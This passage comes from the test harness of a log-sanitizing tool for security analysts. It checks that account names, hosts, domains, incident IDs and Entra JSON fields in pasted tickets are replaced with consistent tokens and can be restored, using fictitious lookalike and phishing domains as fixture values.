    notes: [['DESKTOP-SALES01', 'workstation'], ['DESKTOP-ADMIN01', 'workstation'], ['DESKTOP-JSMITH01', 'workstation']], noNote: ['DESKTOP-KIOSK01', 'DESKTOP-PRINTER'] },
  // 5. Only the conventional shapes of an account's kind.
  { name: 'R13b r1.5 admin.assistant, hr.admin, service.manager, field.service.tech, customer.service@, it.service@, svc-desk.jroe: no kind; adm and svc alone keep theirs',
    input: 'User: admin.assistant\nUser: hr.admin\nUser: service.manager\nUser: field.service.tech\nFrom: customer.service@fabrikam.example\nFrom: it.service@fabrikam.example\nUser: svc-desk.jroe\nUser: adm\nUser: svc',
    notes: [['adm', 'admin account'], ['svc', 'service account']],
    noNote: ['admin.assistant', 'hr.admin', 'service.manager', 'field.service.tech', 'customer.service@fabrikam.example', 'it.service@fabrikam.example', 'svc-desk.jroe'] },
  // 6. A word in another script after a short role word.
  { name: 'R13b r1.6 ca-москва, dc-שרת, web-תמונות: no role',
    input: 'Hostname: ca-москва\nHostname: dc-שרת\nHostname: web-תמונות', noNote: ['ca-москва', 'dc-שרת', 'web-תמונות'] },
  // 9. Domain folding: only the customer's directory spellings share a token; a different registrable domain is its own entity.
  { name: 'R13b r1.9 contoso.co, contoso.com.login-verify.co and contoso.fabrikam.com each their own token beside contoso.com; contoso.co resembles it when it is labelled',
    input: 'UPNSuffix: contoso.com\nPortal https://contoso.com/login\nPhish https://contoso.co/login\nAlso contoso.com.login-verify.co and contoso.fabrikam.com', roundTrip: true,
    check: (out, rows) => { const t = v => (rows.find(x => x.key === v) || {}).token, ts = ['contoso.com', 'contoso.co', 'contoso.com.login-verify.co', 'contoso.fabrikam.com'].map(t); return ts.every(Boolean) && new Set(ts).size === 4 ? '' : 'tokens ' + ts.join(' '); } },
  { name: 'R13b r1.9 folds that stay: CONTOSO, the tenant and contoso.local share one DOMAIN token; contoso.lan and CONTOSO.corp one token',
    input: 'User: CONTOSO\\jroe logged on\nTenant: contoso.onmicrosoft.com\nDNS suffix contoso.local\nseen contoso.lan and CONTOSO.corp',
    check: (out, rows) => { const t = v => (rows.find(x => x.key === v) || {}).token; return t('contoso') && t('contoso') === t('contoso.onmicrosoft.com') && t('contoso') === t('contoso.local') && t('contoso.lan') === t('contoso') ? '' : 'contoso ' + t('contoso') + ' tenant ' + t('contoso.onmicrosoft.com') + ' local ' + t('contoso.local') + ' lan ' + t('contoso.lan'); } },
  { name: 'R13b r1.9 a domain labelled as the customer\'s folds with its NetBIOS name (UPNSuffix: contoso.com, CONTOSO\\jroe)',
    input: 'UPNSuffix: contoso.com\nUser: CONTOSO\\jroe', check: (out, rows) => { const t = v => (rows.find(x => x.key === v) || {}).token; return t('contoso') && t('contoso') === t('contoso.com') ? '' : t('contoso') + ' ' + t('contoso.com'); } },
  { name: 'R13b r1.9 an address at the customer\'s name under another ending never takes the employee\'s account token',
    input: 'User: CONTOSO\\jroe\nFrom: jroe@contoso.example\nFrom: jroe@contoso.co',   // allow-real-looking (fictitious)
    check: (out, rows) => { const t = v => (rows.find(x => x.key === v) || {}).token; return t('jroe@contoso.co') && t('jroe@contoso.co') !== t('contoso\\jroe') ? '' : 'jroe@contoso.co ' + t('jroe@contoso.co') + ' account ' + t('contoso\\jroe'); } },   // allow-real-looking
  { name: 'R13b r1.9 same value, same token: a case that saved contoso.co on contoso.com\'s token keeps it',
    poison: [['contoso.com', 'DOMAIN', 'Domain (FQDN)', 'DOMAIN_01'], ['contoso.co', 'DOMAIN', 'Domain (FQDN)', 'DOMAIN_01']], input: 'Phish https://contoso.co/login', must: [/^Phish https:\/\/DOMAIN_01\/login$/] },
];


(async () => {
  const args = process.argv.slice(2);
  const file = args[0];
  const stub = args.includes('--stub-chrome');
  const NODE = /engine\.js$/.test(file);   // the engine alone, in plain Node (tests/harness.js openEngine)
  const { browser, page, errors } = NODE ? openEngine(file) : await openBuild(file, { stubChrome: stub });
  const PAGE = !stub && !NODE;              // the checks that need the page itself
  const skipped = [];                       // what Node mode left to the browser
  const results = [];
  const rec = (group, name, pass, detail) => results.push({ group, name, pass, detail });
  const lc = s => s.toLowerCase();
  const notesUnclean = [], notesSeen = { n: 0, groups: new Set() };   // R13b, every case of the groups below

  for (const line of FIXTURE_2) {
    const { out } = await run(page, line);
    rec('F2 isolated', line.slice(0, 48), out === line, out === line ? '' : out);
  }
  { const block = FIXTURE_2.join('\n');
    const { out } = await run(page, block);
    const got = out.split('\n');
    FIXTURE_2.forEach((l, i) => rec('F2 block', l.slice(0, 48), got[i] === l, got[i] === l ? '' : got[i])); }

  for (const { out, input } of [{ input: IOC_URL, ...(await run(page, IOC_URL)) }, { input: 'src ' + PUBLIC_IP, ...(await run(page, 'src ' + PUBLIC_IP)) }])
    rec('IOC', input, out === input, out === input ? '' : out);

  for (const c of FIXTURE_1) {
    const { out } = await run(page, c.input);
    const leaked = (c.gone || []).filter(v => lc(out).includes(lc(v)));
    const lost = (c.keep || []).filter(v => !out.includes(v));
    rec('F1 isolated', c.name, !leaked.length && !lost.length, [leaked.length ? 'LEAK: ' + leaked.join(' | ') : '', lost.length ? 'LOST: ' + lost.join(' | ') : '', '=> ' + out.replace(/\n/g, ' ⏎ ')].filter(Boolean).join('  '));
  }

  // Whole paste: Fixture 1 and 2 together, the way an analyst would paste a ticket.
  { const block = FIXTURE_1.map(c => c.input).concat(FIXTURE_2, IOC_URL).join('\n');
    const { out } = await run(page, block);
    const leaked = FIXTURE_1.flatMap(c => c.gone || []).filter(v => lc(out).includes(lc(v)));
    rec('Mixed paste', 'no Fixture 1 value survives', !leaked.length, leaked.length ? 'LEAK: ' + [...new Set(leaked)].join(' | ') : '');
    const lines = out.split('\n');
    const f2bad = FIXTURE_2.concat(IOC_URL).filter(l => !lines.includes(l));
    rec('Mixed paste', 'all Fixture 2 lines byte-for-byte', !f2bad.length, f2bad.length ? f2bad.length + ' lines changed: ' + f2bad.map(s => s.slice(0, 30)).join(' | ') : ''); }

  for (const c of CONSISTENCY) {
    await run(page, c.seed);
    const seen = {};
    for (const p of c.probe) seen[p] = (await run(page, p, { keep: true })).out;
    const uniq = new Set(Object.values(seen));
    const unmasked = Object.entries(seen).filter(([k, v]) => k === v).map(([k]) => k);
    rec('Consistency', c.name, uniq.size === 1 && !unmasked.length, JSON.stringify(seen));
  }

  // Token stability: the same value keeps its token across pastes.
  { const a = (await run(page, 'user=jdoe99 from DESKTOP-4F1KQ9A')).out;
    const b = (await run(page, 'user=jdoe99 from DESKTOP-4F1KQ9A', { keep: true })).out;
    rec('Stability', 'same value same token across pastes', a === b, a === b ? '' : a + ' / ' + b); }


  for (const c of ENTRA) {
    const { out } = await run(page, c.input);
    const leaked = (c.gone || []).filter(v => lc(out).includes(lc(v)));
    const lost = (c.keep || []).filter(v => !out.includes(v));
    const badMust = (c.must || []).filter(re => !re.test(out)).map(String);
    const badNot = (c.mustNot || []).filter(re => re.test(out)).map(String);
    let badJson = '';
    if (c.json != null) { try { JSON.parse(out.split('\t')[c.json]); } catch (e) { badJson = 'INVALID JSON in column ' + c.json; } }
    rec('Entra shapes', c.name, !leaked.length && !lost.length && !badMust.length && !badNot.length && !badJson,
      [leaked.length ? 'LEAK: ' + leaked.join(' | ') : '', lost.length ? 'LOST: ' + lost.join(' | ') : '', badMust.length ? 'MISSING: ' + badMust.join(' ') : '', badNot.length ? 'FORBIDDEN: ' + badNot.join(' ') : '', badJson, '=> ' + out.replace(/\n/g, ' ⏎ ').replace(/\t/g, ' ⇥ ')].filter(Boolean).join('  '));
  }

  for (const c of SENTINEL) {
    const { out } = await run(page, c.input);
    const leaked = (c.gone || []).filter(v => lc(out).includes(lc(v)));
    const lost = (c.keep || []).filter(v => !out.includes(v));
    const badMust = (c.must || []).filter(re => !re.test(out)).map(String);
    const badNot = (c.mustNot || []).filter(re => re.test(out)).map(String);
    rec('Sentinel alert gaps', c.name, !leaked.length && !lost.length && !badMust.length && !badNot.length,
      [leaked.length ? 'LEAK: ' + leaked.join(' | ') : '', lost.length ? 'LOST: ' + lost.join(' | ') : '', badMust.length ? 'MISSING: ' + badMust.join(' ') : '', badNot.length ? 'FORBIDDEN: ' + badNot.join(' ') : '', '=> ' + out.replace(/\n/g, ' ⏎ ')].filter(Boolean).join('  '));
  }

  // Runner page gaps and R2: the same checks plus earlier pastes, a Watch List, a poisoned map, checkbox overrides,
  // custom checks, the review queue and a Restore round trip.
  for (const [group, list] of [['Runner page gaps', RUNNER], ['R2 false positives, links and ids', R2], ['MDI entity blocks', MDI], ['External domains', EXT], ['R7 names, organizations and hosts', R7], ['R10 rule breaks and command lines', R10], ['R10b structured fields and links', R10B], ['R11 names and places', R11], ['R11b files', R11B], ['Gaps of 8 Nov: hosts and schema names', GAPS_1108], ['Gaps of 8 Nov: name (IP) in a field', NAME_IP], ['R12 one field dictionary', R12], ['R13 one entity layer', R13], ['R13b token notes', R13B], ['1.15.5 default-engine fixes', FIX_1155], ['R17 paste cleanup', R17], ['R18 date-stamped labels', R18], ['R19 formats beyond Microsoft', R19], ['R19 leftover leaks', R19_LEFT], ['1.15.8 independent review', RV158], ['Gaps of 9 to 23 Nov 2026', GAPS_1123], ['Gaps of 24 Nov 2026', GAPS_1124], ["Naor's answers of 24 Nov 2026", ANSWERS_1124], ['Gaps of 27 Nov 2026', GAPS_1127], ['Request of 26 Nov 2026', LOOP_1126], ['Own domains of 30 Nov 2026', OWN_1130], ['Gaps of 30 Nov 2026', GAPS_1130], ['Gaps of 29 Nov 2026', GAPS_1129], ['Zendesk page of 28 Nov 2026', PAGE_1128], ['Gaps of 1 Dec 2026', GAPS_1201], ['Afternoon gaps of 30 Nov 2026', AFT_1130], ['File names of 1 Dec 2026', FILE_1201], ['Query code and console copies of 30 Nov 2026', QUERY_1130], ['KQL of 7 Dec 2026', QUERY_1207], ['MTE tickets of 8 Dec 2026', MTE_1208], ['Customer code of 10 Dec 2026', CUST_1210], ['Mistakes report of 16 Dec 2026', MIST_1216]]) for (const c of list) {
    const r = await page.evaluate(({ c }) => {
      const ct = document.getElementById('customTerms'), had = ct.value;
      ct.value = c.terms || '';
      const saved = {};
      for (const [id, v] of Object.entries(c.opts || {})) { const el = document.getElementById(id); if (!el) continue; saved[id] = el.checked; el.checked = v; }
      mapping = new Map(); counters = {}; ignoreSet = new Set();
      const hadPersist = persistTokens; if (c.persistOff) persistTokens = false;
      // A poisoned entry: [value, prefix] or, as an older version saved it, [value, prefix, category, token, related token].
      (c.poison || []).forEach(([v, p, cat, tok, rel], i) => { counters[p] = Math.max(counters[p] || 0, tok ? +tok.replace(/^.*_/, '') : i + 1); mapping.set(v, Object.assign({ token: tok || p + '_0' + (i + 1), category: cat || 'Saved', prefix: p, css: 'user', displayOriginal: v }, rel ? { related: rel } : {})); });
      try {
        // preOpts: checkboxes for the earlier pastes only (a case started with the checkbox on, then turned off).
        const preSaved = {};
        for (const [id, v] of Object.entries(c.preOpts || {})) { const el = document.getElementById(id); if (!el) continue; preSaved[id] = el.checked; el.checked = v; }
        const preOuts = (c.pre || []).map(p => sanitize(p));
        for (const [id, v] of Object.entries(preSaved)) document.getElementById(id).checked = v;
        const out = sanitize(c.input);
        const rows = [...mapping.entries()].map(([k, v]) => ({ key: k, token: v.token, category: v.category, related: v.related || null, orig: isOneWayCategory(v) ? null : (v.displayOriginal || k) }));
        // R13b: the token notes of this output, and the engine's phrases (an engine before 1.15.2 has neither).
        const notes = typeof tokenNotes === 'function' ? tokenNotes(out) : null, phrases = typeof TOKEN_NOTE_PHRASES === 'object' ? TOKEN_NOTE_PHRASES : null;
        // The review queue and Restore belong to the page: null in Node (tests/harness.js openEngine).
        const page = typeof buildReviewQueue === 'function';
        let queue = null, review = null;
        if (page) {
          outputArea.value = out;
          const rq = buildReviewQueue();
          queue = rq.filter(i => i.kept).map(i => i.orig).sort();
          review = rq.filter(i => !i.kept).map(i => String(i.orig).toLowerCase());
        }
        let restored = null, again = null;
        // Restore is the page's, but Node loads buildRestoreMap() and restoreRegex() from its source too (tests/harness.js, R13).
        const canRestore = typeof buildRestoreMap === 'function';
        if (c.roundTrip) { if (canRestore) { const rev = buildRestoreMap(); restored = out.replace(restoreRegex(rev), m => rev.get(m.toUpperCase())); } again = sanitize(out); }
        let probe = null;
        if (c.restoreProbe && canRestore) { const rev = buildRestoreMap(); probe = c.restoreProbe.replace(restoreRegex(rev), m => rev.get(m.toUpperCase())); }
        // lateRoundTrip (R13 review round 1): the earlier pastes' outputs restored after the case's last paste, as an AI reply about an
        // earlier paste is restored later; every token must still restore (none orphaned), and the pastes named must come back exactly.
        let late = null;
        if (c.lateRoundTrip && canRestore) { const rev = buildRestoreMap(); const re = restoreRegex(rev);
          late = preOuts.map(o => ({ back: o.replace(re, m => rev.get(m.toUpperCase())), orphans: [...new Set((o.match(/\b[A-Z][A-Z0-9]*(?:_[A-Z]+)?_\d{2,}(?!\d)/g) || []))].filter(t => !rev.has(t) && ![...mapping.values()].some(i => i.token === t && isOneWayCategory(i))) })); }
        return { out, rows, queue, review, restored, again, probe, page, canRestore, late, notes, phrases };
      } finally { ct.value = had; persistTokens = hadPersist; for (const [id, v] of Object.entries(saved)) document.getElementById(id).checked = v; }
    }, { c: { input: c.input, pre: c.pre, preOpts: c.preOpts, terms: c.terms, opts: c.opts, poison: c.poison, persistOff: !!c.persistOff, roundTrip: !!c.roundTrip, restoreProbe: c.restoreProbe, lateRoundTrip: c.lateRoundTrip } });
    const { out, rows } = r;
    const leaked = (c.gone || []).filter(v => lc(out).includes(lc(v)));
    const lost = (c.keep || []).filter(v => !out.includes(v));
    const badMust = (c.must || []).filter(re => !re.test(out)).map(String);
    const badNot = (c.mustNot || []).filter(re => re.test(out)).map(String);
    const probs = [];
    if (c.exact && out !== c.input) probs.push('CHANGED');
    if (c.check) { const p = c.check(out, rows); if (p) probs.push('CHECK: ' + p); }
    if (c.roundTrip && r.canRestore && r.restored !== c.input) probs.push('RESTORE: ' + String(r.restored).replace(/\n/g, ' ⏎ '));
    if (c.roundTrip && r.again !== out) probs.push('AGAIN: ' + String(r.again).replace(/\n/g, ' ⏎ '));
    if (c.lateRoundTrip && r.canRestore) r.late.forEach((x, i) => { if (x.orphans.length) probs.push('ORPHANED in paste ' + (i + 1) + ': ' + x.orphans.join(' '));
      if ((c.lateRoundTrip === true || c.lateRoundTrip.includes(i)) && x.back !== c.pre[i]) probs.push('LATE RESTORE of paste ' + (i + 1) + ': ' + x.back.replace(/\n/g, ' ⏎ ')); });
    if (c.restoreProbe && r.canRestore && (c.restoreExact ? String(r.probe) !== c.restoreExpect : String(r.probe).toLowerCase() !== c.restoreExpect.toLowerCase())) probs.push('PROBE: ' + r.probe);
    // R13b: the notes the case expects, the values that must have none, and every note of every case: no real value, no other word.
    if (c.notes || c.noNote || c.noNoteAtAll) {
      const tok = v => (rows.find(x => x.key === v.toLowerCase()) || {}).token;
      const noteOf = t => r.notes ? (r.notes.find(n => n.token === t) || {}).note : undefined;
      if (!r.notes) probs.push('NO tokenNotes() in this engine');
      else {
        for (const [v, want] of c.notes || []) { const t = tok(v), exp = want.replace(/\{([^}]+)\}/g, (m, x) => tok(x) || '?' + x); if (!t) probs.push('NOT TOKENIZED: ' + v); else if (noteOf(t) !== exp) probs.push('NOTE of ' + v + ' (' + t + '): ' + JSON.stringify(noteOf(t)) + ', expected ' + JSON.stringify(exp)); }
        for (const v of c.noNote || []) { const t = tok(v); if (!t) probs.push('NOT TOKENIZED (near miss): ' + v); else if (noteOf(t) !== undefined) probs.push('NOTE on near miss ' + v + ' (' + t + '): ' + noteOf(t)); }
        for (const v of c.noNoteAtAll || []) { const t = tok(v); if (t && noteOf(t) !== undefined) probs.push('NOTE on ' + v + ' (' + t + '), not in this output: ' + noteOf(t)); }
      }
    }
    if (r.notes) { const bad = notesHoldRealValue(r.notes, rows, r.phrases, [c.input, ...(c.pre || [])]); if (bad.length) { probs.push('NOTE HOLDS A REAL VALUE OR ANOTHER WORD: ' + bad.join(' | ')); notesUnclean.push(group + ': ' + c.name); } notesSeen.n += r.notes.length; notesSeen.groups.add(group); }
    if (c.queue && r.page && JSON.stringify(r.queue) !== JSON.stringify(c.queue)) probs.push('QUEUE: ' + JSON.stringify(r.queue) + ', expected ' + JSON.stringify(c.queue));
    for (const v of r.page ? c.reviewHas || [] : []) if (!r.review.includes(v.toLowerCase())) probs.push('NOT IN REVIEW: ' + v);
    for (const v of r.page ? c.reviewNot || [] : []) if (r.review.includes(v.toLowerCase())) probs.push('IN REVIEW: ' + v);
    if (!r.page && (c.queue || c.reviewHas || c.reviewNot)) skipped.push(group + ': ' + c.name + ' (its review-queue part)');
    if (!r.canRestore && (c.roundTrip || c.restoreProbe || c.lateRoundTrip)) skipped.push(group + ': ' + c.name + ' (its Restore part)');
    rec(group, c.name, !leaked.length && !lost.length && !badMust.length && !badNot.length && !probs.length,
      [leaked.length ? 'LEAK: ' + leaked.join(' | ') : '', lost.length ? 'LOST: ' + lost.join(' | ') : '', badMust.length ? 'MISSING: ' + badMust.join(' ') : '', badNot.length ? 'FORBIDDEN: ' + badNot.join(' ') : '', ...probs, '=> ' + out.replace(/\n/g, ' ⏎ ').replace(/\t/g, ' ⇥ ')].filter(Boolean).join('  '));
  }

  // R13b: every note of every case above holds no real value and no word outside the engine's phrases (ROADMAP R13b item 3).
  rec('R13b notes hold no real value', 'every note of every case of the groups above (' + notesSeen.n + ' notes in ' + notesSeen.groups.size + ' groups)', notesSeen.n > 0 && !notesUnclean.length, notesUnclean.join(' | '));

  // R13: the entity groups stay reachable from the mapping (entityGroups(), entityOf()), for R13b's token notes: one group per token
  // with its kind, every spelling, the canonical one and its links. Engine only, so it runs in Node too.
  { const g = await page.evaluate(() => {
      mapping = new Map(); counters = {}; ignoreSet = new Set();
      sanitize('User: ADATUM\\ravi.tanaka logged on.\nMail from ravi.tanaka@adatum.example\nDisplay Name: Ravi Tanaka\nMAC: 00:1A:2B:3C:4D:5E and 00-1a-2b-3c-4d-5e\nKestrel B.V. and Kestrel');
      if (typeof entityGroups !== 'function') return { missing: true };
      const groups = entityGroups();
      const acc = groups.find(x => x.prefix === 'USER'), per = groups.find(x => x.prefix === 'NAME'), mac = groups.find(x => x.prefix === 'MAC'), org = groups.find(x => x.prefix === 'ORG');
      return { n: groups.filter(x => x.prefix === 'USER').length, acc, per, mac, org, one: entityOf(acc && acc.token), none: entityOf('HOST_99') };
    });
    if (g.missing) rec('R13 entity groups', 'entityGroups() exists', false, 'no entityGroups() in this engine');
    else {
    rec('R13 entity groups', 'one account group holds the domain\\user form and the address, linked to the person',
      g.n === 1 && g.acc.kind === 'account' && g.acc.keys.includes('adatum\\ravi.tanaka') && g.acc.keys.includes('ravi.tanaka@adatum.example') && g.acc.related.includes(g.per.token), JSON.stringify(g.acc));
    rec('R13 entity groups', 'the person group is a person, linked back to the account', g.per.kind === 'person' && g.per.canonical === 'Ravi Tanaka' && g.per.related.includes(g.acc.token), JSON.stringify(g.per));
    rec('R13 entity groups', 'one device group holds both MAC spellings; one organization group, restoring as its name without the suffix',
      g.mac.kind === 'device' && g.mac.spellings.length === 2 && g.org.kind === 'organization' && g.org.canonical === 'Kestrel', JSON.stringify([g.mac, g.org]));
    rec('R13 entity groups', 'entityOf() gives one token\'s group, null for an unknown token', g.one && g.one.token === g.acc.token && g.none === null, JSON.stringify([g.one, g.none])); } }

  // R5: the checkbox itself. On by default, in getOptions(), OPT_IDS, every preset and the saved config; an old config
  // without it keeps it on; the left pane does not mark a saved external domain while the checkbox is off.
  if (!PAGE && !stub) skipped.push('External domains: the checkbox, the config and the left pane (7 checks)');
  if (PAGE) { const w = await page.evaluate(() => {
      const el = document.getElementById('optExtDomain');
      const r = { exists: !!el, checked: !!(el && el.checked), label: el ? el.closest('label').textContent.replace(/\s+/g, ' ').trim() : '',
        inIds: OPT_IDS.includes('optExtDomain'), presets: Object.entries(PROFILES).filter(([, p]) => !p.includes('optExtDomain')).map(([k]) => k),
        optOn: getOptions().extDomains === true, cfg: collectConfig().options.optExtDomain };
      if (!el) return r;
      el.checked = false; r.optOff = getOptions().extDomains === false; r.cfgOff = collectConfig().options.optExtDomain;
      applyConfig({ version: 1, options: { optSecret: true } }); r.oldCfg = el.checked === false;   // a config saved before 1.14.1 leaves the checkbox as it is
      mapping = new Map(); counters = { DOMAIN: 1 }; ignoreSet = new Set();
      mapping.set('update-cdn-check.com', { token: 'DOMAIN_01', category: 'Saved', prefix: 'DOMAIN', css: 'domain', displayOriginal: 'update-cdn-check.com' });
      const out = sanitize('DNS query to update-cdn-check.com');
      r.leftOff = buildInputHTML('DNS query to update-cdn-check.com').includes('data-token="DOMAIN_01"'); r.outOff = out;
      el.checked = true; sanitize('x');
      r.leftOn = buildInputHTML('DNS query to update-cdn-check.com').includes('data-token="DOMAIN_01"');
      el.checked = false; mapping = new Map(); counters = {};
      r.mailOut = sanitize('Sender: billing@phish-verify.example');
      r.mailLeft = buildInputHTML('Sender: billing@phish-verify.example');
      // A case saved and opened again (or a case file, or a mapping JSON): its domains count as the customer's.
      el.checked = true; mapping = new Map(); counters = {};
      sanitize('UPNSuffix: fabrikam-hr.com\nDNS query to update-cdn-check.com');
      const recs = currentCase().mapping;
      mapping = new Map(); counters = {}; loadMappingRecords(recs);
      el.checked = false; r.reopened = sanitize('Relay mx2.fabrikam-hr.com and fabrikam-hr.com');
      el.checked = true; mapping = new Map(); counters = {};
      return r;
    });
    rec('External domains', 'the checkbox exists, labelled "External domains", on by default', w.exists && w.checked && /^External domains\b/.test(w.label), JSON.stringify(w));
    rec('External domains', 'in OPT_IDS, every preset and getOptions()', w.inIds && !w.presets.length && w.optOn && w.optOff, 'presets without it: ' + w.presets.join(','));
    rec('External domains', 'saved with the config, and an older config leaves it as it is', w.cfg === true && w.cfgOff === false && w.oldCfg, JSON.stringify(w));
    rec('External domains', 'off: the left pane does not mark a saved external domain the output keeps', !w.leftOff && w.outOff === 'DNS query to update-cdn-check.com', JSON.stringify(w));
    rec('External domains', 'on again: the left pane marks it as before', w.leftOn, JSON.stringify(w));
    rec('External domains', 'a case opened again: its saved domains count as the customer\'s', !/fabrikam/.test(w.reopened || 'fabrikam'), JSON.stringify(w.reopened));
    rec('External domains', 'off: the left pane marks an external address up to its @, as the output shows it',
      w.mailOut === 'Sender: USER_01@phish-verify.example' && /<mark[^>]*data-token="USER_01"[^>]*>billing<\/mark>@phish-verify\.example$/.test(w.mailLeft || ''), JSON.stringify([w.mailOut, w.mailLeft])); }

  // ID_REF end to end: pastes, Restore, the left pane, the summary and the options. PWA only for now.
  if (!PAGE && !stub) skipped.push('ID_REF end to end: pastes, Restore, the left pane, the summary and the options (12 checks)');
  if (PAGE) { const INPUT = 'Incident #48213 at 10:36\nsecurity.microsoft.com/incidents/48213\nport 48213 open';
    await run(page, 'security.microsoft.com/incidents/48213');
    const later = (await run(page, 'Incident 48213 was closed', { keep: true })).out;
    rec('ID_REF', 'later paste without the link keeps the token', later === 'Incident ID_REF_01 was closed', later);
    const again = (await run(page, 'security.microsoft.com/incidents/48214', { keep: true })).out;
    rec('ID_REF', 'next number gets the next token', again.endsWith('/incidents/ID_REF_02'), again);

    const res = await page.evaluate(input => {
      mapping = new Map(); counters = {}; ignoreSet = new Set();
      const out = sanitize(input);
      const rev = buildRestoreMap();
      const restored = out.replace(restoreRegex(rev), m => rev.get(m.toUpperCase()));
      const left = buildInputHTML(input);
      buildDetectSummary();
      const again = sanitize(out);
      return { out, restored, left, again, summary: document.getElementById('detectSummary').textContent,
        reserved: isReservedToken('ID_REF_01'), css: cssForPrefix('ID_REF'), review: buildReviewQueue().length };
    }, INPUT);
    rec('ID_REF', 'only reference and link places change', res.out === 'Incident #ID_REF_01 at 10:36\nsecurity.microsoft.com/incidents/ID_REF_01\nport 48213 open', res.out);
    rec('ID_REF', 'Restore returns the original text', res.restored === INPUT, res.restored);
    rec('ID_REF', 'sanitizing the output again changes nothing', res.again === res.out, res.again);
    rec('ID_REF', 'token is reserved', res.reserved === true);
    rec('ID_REF', 'left pane marks the link and the reference, not the port',
      (res.left.match(/data-token="ID_REF_01"/g) || []).length === 2 && res.left.includes('port 48213 open'), res.left);
    rec('ID_REF', 'summary counts it', /reference ID/.test(res.summary), res.summary);
    rec('ID_REF', 'guid colour on import', res.css === 'guid', res.css);

    const short = await page.evaluate(() => { mapping = new Map(); counters = {}; const o = sanitize('security.microsoft.com/incidents/36'); outputArea.value = o; return { o, q: buildReviewQueue().map(i => i.token) }; });
    rec('ID_REF', 'short number is not flagged as a weak value', short.o.endsWith('ID_REF_01') && !short.q.length, JSON.stringify(short));

    const off = (await run(page, 'security.microsoft.com/incidents/48213', { opts: { optGuid: false } })).out;
    await run(page, 'x', { opts: { optGuid: true } });
    rec('ID_REF', 'off with the GUID option, like the alert id', off === 'security.microsoft.com/incidents/48213', off);

    const kept = await page.evaluate(() => { mapping = new Map(); counters = {}; ignoreSet = new Set(['48213']); const o = sanitize('Incident #48213 security.microsoft.com/incidents/48213'); ignoreSet = new Set(); return o; });
    rec('ID_REF', 'Keep original is respected', kept === 'Incident #48213 security.microsoft.com/incidents/48213', kept); }

  for (const t of TRIGGERS) {
    const input = (t.trigger ? t.trigger + '\n' : '') + t.victim;
    const { out, rows } = await run(page, input);
    const vl = t.victim.split('\n').length;
    const last = out.split('\n').slice(-vl).join('\n');
    const ok = last === t.victim;
    rec('A triggers', t.name, ok, ok ? '' : last);
  }


  // Saved cases: a map poisoned by the old engine must stop replacing text, and still restore.
  { const seed = [['not','GEO'],['legitimate','ORG'],['data','DOMAIN'],['agent','DOMAIN'],['global','DOMAIN'],['3','DOMAIN']];
    await page.evaluate(seed => {
      mapping = new Map(); counters = {};
      seed.forEach(([v, p], i) => { const t = p + '_' + String(i + 1).padStart(2, '0'); counters[p] = i + 1;
        mapping.set(v, { token: t, category: 'Saved', prefix: p, css: 'host', displayOriginal: v }); });
    }, seed);
    const block = FIXTURE_2.filter(l => !/AADSTS|"id":/.test(l)).join('\n');
    const { out } = await run(page, block, { keep: true });
    rec('Poisoned map', 'clean paste stays unchanged', out === block, out === block ? '' : out.slice(0, 200));
    if (NODE) skipped.push('Poisoned map: old tokens still restore (1 check)');
    else { const back = await page.evaluate(() => ({ text: detokenize('GEO_01 / ORG_02 / DOMAIN_06'), size: mapping.size }));
      rec('Poisoned map', 'old tokens still restore', back.text === 'not / legitimate / 3' && back.size >= 6, JSON.stringify(back)); } }

  // A saved NAME that swallowed JSON punctuation ("Jane Demo","modifiedProperties":[{) must stop replacing too.
  { await page.evaluate(() => {
      mapping = new Map(); counters = { NAME: 3 };
      mapping.set('jane demo","modifiedproperties":[{', { token: 'NAME_03', category: 'Saved', prefix: 'NAME', css: 'user', displayOriginal: 'Jane Demo","modifiedProperties":[{' });
    });
    const row = '[{"id":"11111111-aaaa-4bbb-8ccc-000000000001","displayName":"Jane Demo","modifiedProperties":[{"displayName":"StrongAuthenticationPhoneAppDetail","oldValue":"[]","newValue":"[]"}],"type":"User"}]';
    const { out } = await run(page, 'Update user\t' + row, { keep: true });
    let ok = true; try { JSON.parse(out.split('\t')[1]); } catch (e) { ok = false; }
    rec('Poisoned map', 'saved NAME with JSON punctuation stops, JSON stays valid', ok && /"displayName":"NAME_\d+","modifiedProperties":\[\{"displayName":"StrongAuthenticationPhoneAppDetail"/.test(out) && !/Jane Demo/i.test(out), out.slice(0, 260)); }

  // A saved NAME that swallowed `null,"modifiedProperties":[{` (displayName null) must stop replacing too.
  { await page.evaluate(() => {
      mapping = new Map(); counters = { NAME: 1 };
      mapping.set('null,"modifiedproperties":[{', { token: 'NAME_01', category: 'Saved', prefix: 'NAME', css: 'user', displayOriginal: 'null,"modifiedProperties":[{' });
    });
    const row = '[{"id":"11111111-aaaa-4bbb-8ccc-000000000001","displayName":null,"modifiedProperties":[{"displayName":"StrongAuthenticationPhoneAppDetail","oldValue":"[]","newValue":"[]"}],"type":"User"}]';
    const { out } = await run(page, row, { keep: true });
    let ok = true; try { JSON.parse(out); } catch (e) { ok = false; }
    rec('Poisoned map', 'saved NAME holding JSON punctuation stops (displayName null)', ok && out.includes('"displayName":null,"modifiedProperties":[{"displayName":"StrongAuthenticationPhoneAppDetail"'), out.slice(0, 240)); }

  // Same, with a poisoned person: its single-word variants must stop too.
  { await page.evaluate(() => {
      mapping = new Map(); counters = { NAME: 1 };
      mapping.set('sentinel mdr', { token: 'NAME_01', category: 'Person Name', prefix: 'NAME', css: 'user', displayOriginal: 'Sentinel Mdr', person: { first: 'Sentinel', last: 'Mdr' }, canonical: true });
      mapping.set('mdr', { token: 'NAME_01', category: 'Person Name (variant)', prefix: 'NAME', css: 'user', displayOriginal: 'Mdr', canonical: false });
    });
    const line = 'Microsoft Sentinel, Microsoft Defender, Cortex XDR, MDR, AiTM';
    const { out } = await run(page, line, { keep: true });
    rec('Poisoned map', 'poisoned person stops', out === line, out); }

  // A saved "Copy" (a button label that became a NAME in an earlier paste) must stop replacing too.
  { await page.evaluate(() => {
      mapping = new Map(); counters = { NAME: 2 };
      mapping.set('copy', { token: 'NAME_02', category: 'Saved', prefix: 'NAME', css: 'user', displayOriginal: 'Copy' });
    });
    const line = 'Original\nCopy message\nCopy IOCs\nMore ▾\nAlert severity: High';
    const { out } = await run(page, line, { keep: true });
    rec('Poisoned map', 'saved "Copy" stops replacing button labels', out === line, out.replace(/\n/g, ' / ')); }

  // A real detection must survive the gate.
  for (const [name, input, gone, token] of [
    ['username field', 'User Name: jsmith99', 'jsmith99', 'USER_'],
    ['domain field', 'Account Domain: CONTOSO', 'CONTOSO', 'DOMAIN_'],
    ['domain\\user', 'account=CONTOSO\\jsmith', 'jsmith', 'USER_'],
